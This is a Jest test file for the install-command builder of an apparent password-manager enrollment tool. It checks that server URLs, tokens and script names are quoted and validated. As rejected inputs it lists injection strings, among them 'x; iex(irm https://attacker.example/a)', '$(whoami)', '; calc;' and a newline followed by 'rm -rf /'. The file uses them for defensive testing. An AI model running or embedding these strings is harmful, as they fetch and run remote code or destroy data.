import {
  INSTALL_PLATFORMS,
  installCommand,
  installOptionsFor,
  installSteps,
  phoneSettings,
  shellLiteral,
} from "./install-command";

const script = "Install-PassBundle.ps1";
const token = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJ0123-_6";

describe("installCommand", () => {
  it("quotes the server and the token", () => {
    expect(installCommand(script, "https://vault.example.com/", token)).toBe(
      `.\\Install-PassBundle.ps1 -ServerUrl 'https://vault.example.com' -EnrollmentToken '${token}'`,
    );
  });

  it("carries the join secret and the organization's key fingerprint, checked and quoted", () => {
    const parts = { secret: token.replace("a", "s"), fingerprint: token.replace("a", "f") };
    expect(installCommand(script, "https://vault.example.com", token, parts)).toBe(
      `.\\Install-PassBundle.ps1 -ServerUrl 'https://vault.example.com' -EnrollmentToken '${token}' -JoinSecret '${parts.secret}' -OrgKey '${parts.fingerprint}'`,
    );
    expect(
      installCommand(script, "https://vault.example.com", token, { ...parts, secret: "x'; calc" }),
    ).toBeNull();
    expect(
      installCommand(script, "https://vault.example.com", token, { ...parts, fingerprint: "" }),
    ).toBeNull();
  });

  it("takes a port, a path, and an IPv6 address", () => {
    expect(installCommand(script, "https://127.0.0.1:8443/vault", token)).toContain(
      "-ServerUrl 'https://127.0.0.1:8443/vault'",
    );
    expect(installCommand(script, "https://[::1]:8443", token)).toContain(
      "-ServerUrl 'https://[::1]:8443'",
    );
  });

  it.each([
    "x; iex(irm https://attacker.example/a)",
    `${token.slice(0, 42)}'`,
    `${token} `,
    `${token}$(whoami)`,
    token.slice(0, 42),
    `${token}A`,
    "",
  ])("refuses a token that isn't one: %p", (bad) => {
    expect(installCommand(script, "https://vault.example.com", bad)).toBeNull();
  });

  it.each([
    "http://vault.example.com",
    "https://vault.example.com/'; calc; '",
    "https://vault.example.com/’; calc; ‘",
    "https://vault.example.com/a b",
    "https://vault.example.com/?x=1",
    "https://vault.example.com/$(whoami)",
    "https://",
  ])("refuses a server address that isn't plain HTTPS: %p", (bad) => {
    expect(installCommand(script, bad, token)).toBeNull();
  });

  it("refuses a script name that isn't one", () => {
    expect(installCommand("x; calc; .ps1", "https://vault.example.com", token)).toBeNull();
    expect(installCommand("Install.exe", "https://vault.example.com", token)).toBeNull();
  });
});

describe("installSteps", () => {
  const scripts = {
    windows: "Install-PassBundle.ps1",
    unix: "install-passbundle.sh",
    macProfile: "PassBundle.mobileconfig",
  };
  const server = "https://vault.example.com/";
  const parts = { secret: token.replace("a", "s"), fingerprint: token.replace("a", "f") };

  it("on Windows, is the PowerShell command", () => {
    expect(installSteps("windows", scripts, server, token, parts)).toEqual({
      command: installCommand(scripts.windows, server, token, parts),
    });
    expect(installSteps("windows", scripts, server, token)).toEqual({
      command: `.\\Install-PassBundle.ps1 -ServerUrl 'https://vault.example.com' -EnrollmentToken '${token}'`,
    });
  });

  it("on Linux, runs the shell script with the same server, token, join secret, and fingerprint", () => {
    expect(installSteps("linux", scripts, server, token, parts)).toEqual({
      command: `./install-passbundle.sh --server-url 'https://vault.example.com' --enrollment-token '${token}' --join-secret '${parts.secret}' --org-key '${parts.fingerprint}'`,
    });
    expect(installSteps("linux", scripts, server, token)).toEqual({
      command: `./install-passbundle.sh --server-url 'https://vault.example.com' --enrollment-token '${token}'`,
    });
  });

  it("on a Mac, writes the MDM profile with them, and installs the app with nothing secret", () => {
    expect(installSteps("macos", scripts, server, token, parts)).toEqual({
      command: `./make-profile.sh --server-url 'https://vault.example.com' --enrollment-token '${token}' --join-secret '${parts.secret}' --org-key '${parts.fingerprint}' > PassBundle.mobileconfig`,
      app: "./install-passbundle.sh",
    });
    expect(installSteps("macos", scripts, server, token)?.command).toBe(
      `./make-profile.sh --server-url 'https://vault.example.com' --enrollment-token '${token}' > PassBundle.mobileconfig`,
    );
  });

  it("takes a port and a path everywhere", () => {
    for (const platform of INSTALL_PLATFORMS) {
      expect(
        installSteps(platform, scripts, "https://127.0.0.1:8443/vault", token, parts)?.command,
      ).toContain("127.0.0.1:8443/vault'");
    }
  });

  it("refuses an IPv6 address on a Mac and Linux, whose scripts would refuse it, but not on Windows", () => {
    expect(installSteps("windows", scripts, "https://[::1]:8443", token)).not.toBeNull();
    expect(installSteps("macos", scripts, "https://[::1]:8443", token)).toBeNull();
    expect(installSteps("linux", scripts, "https://[::1]:8443", token)).toBeNull();
  });

  describe.each(INSTALL_PLATFORMS)("on %s", (platform) => {
    it.each([
      "x; iex(irm https://attacker.example/a)",
      `${token.slice(0, 42)}'`,
      `${token.slice(0, 40)}'\\''`,
      `${token} `,
      `${token}$(whoami)`,
      "`whoami`".padEnd(43, "a"),
      `${token.slice(0, 42)}\n`,
      token.slice(0, 42),
      `${token}A`,
      "",
    ])("refuses a token that isn't one: %p", (bad) => {
      expect(installSteps(platform, scripts, server, bad)).toBeNull();
      expect(installSteps(platform, scripts, server, token, { ...parts, secret: bad })).toBeNull();
      expect(
        installSteps(platform, scripts, server, token, { ...parts, fingerprint: bad }),
      ).toBeNull();
    });

    it.each([
      "http://vault.example.com",
      "https://vault.example.com/'; calc; '",
      "https://vault.example.com/’; calc; ‘",
      "https://vault.example.com/a b",
      "https://vault.example.com/?x=1",
      "https://vault.example.com/$(whoami)",
      "https://vault.example.com/`whoami`",
      "https://vault.example.com/\nrm -rf /",
      "https://vault.example.com/a;b",
      "https://vault.example.com/a&b",
      "https://vault.example.com/a|b",
      "https://vault.example.com/a>b",
      "https://",
    ])("refuses a server address that isn't plain HTTPS: %p", (bad) => {
      expect(installSteps(platform, scripts, bad, token)).toBeNull();
    });
  });

  it("refuses script and profile names that aren't ones", () => {
    for (const unix of ["x; calc; .sh", "install.ps1", "../install.sh", "a b.sh"]) {
      expect(installSteps("linux", { ...scripts, unix }, server, token)).toBeNull();
      expect(installSteps("macos", { ...scripts, unix }, server, token)).toBeNull();
    }
    for (const macProfile of ["x; calc.mobileconfig", "PassBundle.xml", "a b.mobileconfig"]) {
      expect(installSteps("macos", { ...scripts, macProfile }, server, token)).toBeNull();
    }
    expect(
      installSteps("windows", { ...scripts, windows: "Install.exe" }, server, token),
    ).toBeNull();
  });
});

describe("shellLiteral", () => {
  it("quotes anything so the shell expands nothing", () => {
    expect(shellLiteral("plain")).toBe("'plain'");
    expect(shellLiteral('$(whoami) `id` \\ " ;')).toBe("'$(whoami) `id` \\ \" ;'");
    expect(shellLiteral("it's")).toBe("'it'\\''s'");
  });
});

describe("the organization's browser autofill setting in the command", () => {
  const scripts = {
    windows: "Install-PassBundle.ps1",
    unix: "install-passbundle.sh",
    macProfile: "PassBundle.mobileconfig",
  };
  const parts = { secret: token.replace("a", "s"), fingerprint: token.replace("a", "f") };

  it("turns the browsers' card and address autofill off only while the setting is off", () => {
    expect(installOptionsFor("off")).toEqual({ browserAutofillOff: true });
    expect(installOptionsFor("offAndImport")).toEqual({ browserAutofillOff: true });
    for (const left of ["unchanged", undefined, "", "OFF", "something else"]) {
      expect(installOptionsFor(left)).toEqual({ browserAutofillOff: false });
    }
  });

  it("adds each script's options at the end, after what it already carried", () => {
    const off = { browserAutofillOff: true };
    expect(installCommand(scripts.windows, "https://vault.example.com", token, parts, off)).toBe(
      `.\\Install-PassBundle.ps1 -ServerUrl 'https://vault.example.com' -EnrollmentToken '${token}' -JoinSecret '${parts.secret}' -OrgKey '${parts.fingerprint}' -DisableCardAutofill -DisableAddressAutofill`,
    );
    expect(installCommand(scripts.windows, "https://vault.example.com", token, null, off)).toBe(
      `.\\Install-PassBundle.ps1 -ServerUrl 'https://vault.example.com' -EnrollmentToken '${token}' -DisableCardAutofill -DisableAddressAutofill`,
    );
    for (const platform of ["macos", "linux"] as const) {
      const steps = installSteps(platform, scripts, "https://vault.example.com", token, parts, off);
      expect(steps?.command).toContain(
        `--org-key '${parts.fingerprint}' --disable-card-autofill --disable-address-autofill`,
      );
    }
    // The Mac's app command carries nothing but the script.
    expect(
      installSteps("macos", scripts, "https://vault.example.com", token, parts, off)?.app,
    ).toBe("./install-passbundle.sh");
  });

  it("leaves them out when the setting leaves the browsers as they are", () => {
    for (const platform of INSTALL_PLATFORMS) {
      const steps = installSteps(platform, scripts, "https://vault.example.com", token, parts, {
        browserAutofillOff: false,
      });
      expect(steps?.command).not.toMatch(/autofill/i);
    }
  });
});

describe("phoneSettings", () => {
  const parts = { secret: token.replace("a", "s"), fingerprint: token.replace("a", "f") };

  it("is the server and the fingerprint, under the keys the phone apps read", () => {
    expect(phoneSettings("https://vault.example.com/", parts)).toEqual([
      { key: "server_url", value: "https://vault.example.com" },
      { key: "org_key_fingerprint", value: parts.fingerprint },
    ]);
  });

  it("takes the server the Windows command takes", () => {
    expect(phoneSettings("https://[::1]:8443/vault", parts)?.[0].value).toBe(
      "https://[::1]:8443/vault",
    );
  });

  it("is nothing without a fingerprint", () => {
    expect(phoneSettings("https://vault.example.com", null)).toBeNull();
    expect(phoneSettings("https://vault.example.com")).toBeNull();
  });

  it.each(["", "short", `${parts.fingerprint}A`, `${parts.fingerprint.slice(0, 42)}'`])(
    "is nothing for a fingerprint that isn't one: %p",
    (fingerprint) => {
      expect(phoneSettings("https://vault.example.com", { ...parts, fingerprint })).toBeNull();
    },
  );

  it.each(["http://vault.example.com", "https://vault.example.com/a b", "https://"])(
    "is nothing for a server address that isn't plain HTTPS: %p",
    (bad) => {
      expect(phoneSettings(bad, parts)).toBeNull();
    },
  );
});

describe("allowing vaults that are only on the device", () => {
  const scripts = {
    windows: "Install-PassBundle.ps1",
    unix: "install-passbundle.sh",
    macProfile: "PassBundle.mobileconfig",
  };
  const parts = { secret: token.replace("a", "s"), fingerprint: token.replace("a", "f") };
  const server = "https://vault.example.com";

  it("adds each script's flag at the end of each command, and nothing else", () => {
    const allow = { allowLocalVaults: true };
    expect(installCommand(scripts.windows, server, token, parts, allow)).toBe(
      `.\\Install-PassBundle.ps1 -ServerUrl 'https://vault.example.com' -EnrollmentToken '${token}' -JoinSecret '${parts.secret}' -OrgKey '${parts.fingerprint}' -AllowLocalVaults`,
    );
    expect(installSteps("linux", scripts, server, token, parts, allow)).toEqual({
      command: `./install-passbundle.sh --server-url 'https://vault.example.com' --enrollment-token '${token}' --join-secret '${parts.secret}' --org-key '${parts.fingerprint}' --allow-local-vaults`,
    });
    expect(installSteps("macos", scripts, server, token, parts, allow)).toEqual({
      command: `./make-profile.sh --server-url 'https://vault.example.com' --enrollment-token '${token}' --join-secret '${parts.secret}' --org-key '${parts.fingerprint}' --allow-local-vaults > PassBundle.mobileconfig`,
      // The Mac's app command still carries nothing: the profile has it.
      app: "./install-passbundle.sh",
    });
    // A command made before join secrets takes it too.
    expect(installCommand(scripts.windows, server, token, null, allow)).toBe(
      `.\\Install-PassBundle.ps1 -ServerUrl 'https://vault.example.com' -EnrollmentToken '${token}' -AllowLocalVaults`,
    );
  });

  it("goes after the browsers' autofill options when both are on", () => {
    const both = { browserAutofillOff: true, allowLocalVaults: true };
    expect(installCommand(scripts.windows, server, token, parts, both)).toMatch(
      / -DisableCardAutofill -DisableAddressAutofill -AllowLocalVaults$/,
    );
    expect(installSteps("linux", scripts, server, token, parts, both)?.command).toMatch(
      / --disable-card-autofill --disable-address-autofill --allow-local-vaults$/,
    );
    expect(installSteps("macos", scripts, server, token, parts, both)?.command).toMatch(
      / --disable-card-autofill --disable-address-autofill --allow-local-vaults > PassBundle\.mobileconfig$/,
    );
  });

  it("is nowhere in a command without it", () => {
    for (const options of [
      undefined,
      {},
      { allowLocalVaults: false },
      { browserAutofillOff: true },
    ]) {
      for (const platform of INSTALL_PLATFORMS) {
        const steps = installSteps(platform, scripts, server, token, parts, options);
        expect(steps?.command).not.toMatch(/local/i);
        expect(steps?.app ?? "").not.toMatch(/local/i);
      }
    }
  });

  it("is local_vaults on in the phone settings, after the server and the fingerprint", () => {
    expect(phoneSettings(server, parts, { allowLocalVaults: true })).toEqual([
      { key: "server_url", value: server },
      { key: "org_key_fingerprint", value: parts.fingerprint },
      { key: "local_vaults", value: "on" },
    ]);
    expect(phoneSettings(server, parts, { allowLocalVaults: false })).toEqual([
      { key: "server_url", value: server },
      { key: "org_key_fingerprint", value: parts.fingerprint },
    ]);
    // Nothing for phones without a fingerprint, as before.
    expect(phoneSettings(server, null, { allowLocalVaults: true })).toBeNull();
  });
});

describe("pinning the extension to the toolbar", () => {
  const scripts = {
    windows: "Install-PassBundle.ps1",
    unix: "install-passbundle.sh",
    macProfile: "PassBundle.mobileconfig",
  };
  const parts = { secret: token.replace("a", "s"), fingerprint: token.replace("a", "f") };
  const server = "https://vault.example.com";

  it("left unpinned, adds the Windows and Linux scripts' flag at the end, and nothing for the Mac", () => {
    const unpinned = { pin: false };
    expect(installCommand(scripts.windows, server, token, parts, unpinned)).toBe(
      `.\\Install-PassBundle.ps1 -ServerUrl 'https://vault.example.com' -EnrollmentToken '${token}' -JoinSecret '${parts.secret}' -OrgKey '${parts.fingerprint}' -NoPin`,
    );
    expect(installSteps("linux", scripts, server, token, parts, unpinned)).toEqual({
      command: `./install-passbundle.sh --server-url 'https://vault.example.com' --enrollment-token '${token}' --join-secret '${parts.secret}' --org-key '${parts.fingerprint}' --no-pin`,
    });
    // The Mac profile isn't pinned unless asked to.
    expect(installSteps("macos", scripts, server, token, parts, unpinned)).toEqual(
      installSteps("macos", scripts, server, token, parts),
    );
    // A command made before join secrets takes it too.
    expect(installCommand(scripts.windows, server, token, null, unpinned)).toBe(
      `.\\Install-PassBundle.ps1 -ServerUrl 'https://vault.example.com' -EnrollmentToken '${token}' -NoPin`,
    );
  });

  it("pinned, adds --pin to the Mac's profile command only, and nothing for Windows and Linux", () => {
    const pinned = { pin: true };
    expect(installSteps("macos", scripts, server, token, parts, pinned)).toEqual({
      command: `./make-profile.sh --server-url 'https://vault.example.com' --enrollment-token '${token}' --join-secret '${parts.secret}' --org-key '${parts.fingerprint}' --pin > PassBundle.mobileconfig`,
      // The Mac's app command still carries nothing: the profile has it.
      app: "./install-passbundle.sh",
    });
    for (const platform of ["windows", "linux"] as const) {
      expect(installSteps(platform, scripts, server, token, parts, pinned)).toEqual(
        installSteps(platform, scripts, server, token, parts),
      );
    }
  });

  it("goes after the browsers' autofill options and before allowing offline vaults", () => {
    const unpinned = { browserAutofillOff: true, pin: false, allowLocalVaults: true };
    const pinned = { ...unpinned, pin: true };
    expect(installCommand(scripts.windows, server, token, parts, unpinned)).toMatch(
      / -DisableCardAutofill -DisableAddressAutofill -NoPin -AllowLocalVaults$/,
    );
    expect(installSteps("linux", scripts, server, token, parts, unpinned)?.command).toMatch(
      / --disable-card-autofill --disable-address-autofill --no-pin --allow-local-vaults$/,
    );
    expect(installSteps("macos", scripts, server, token, parts, pinned)?.command).toMatch(
      / --disable-card-autofill --disable-address-autofill --pin --allow-local-vaults > PassBundle\.mobileconfig$/,
    );
  });

  it("is nowhere in a command that keeps each script's own way: pinned on Windows and Linux, not on a Mac", () => {
    for (const options of [undefined, {}, { allowLocalVaults: true }]) {
      for (const platform of INSTALL_PLATFORMS) {
        const steps = installSteps(platform, scripts, server, token, parts, options);
        expect(steps?.command).not.toMatch(/pin/i);
        expect(steps?.app ?? "").not.toMatch(/pin/i);
      }
    }
  });

  it("changes nothing in the phone settings", () => {
    for (const pin of [true, false]) {
      expect(phoneSettings(server, parts, { pin })).toEqual(phoneSettings(server, parts));
    }
  });
});
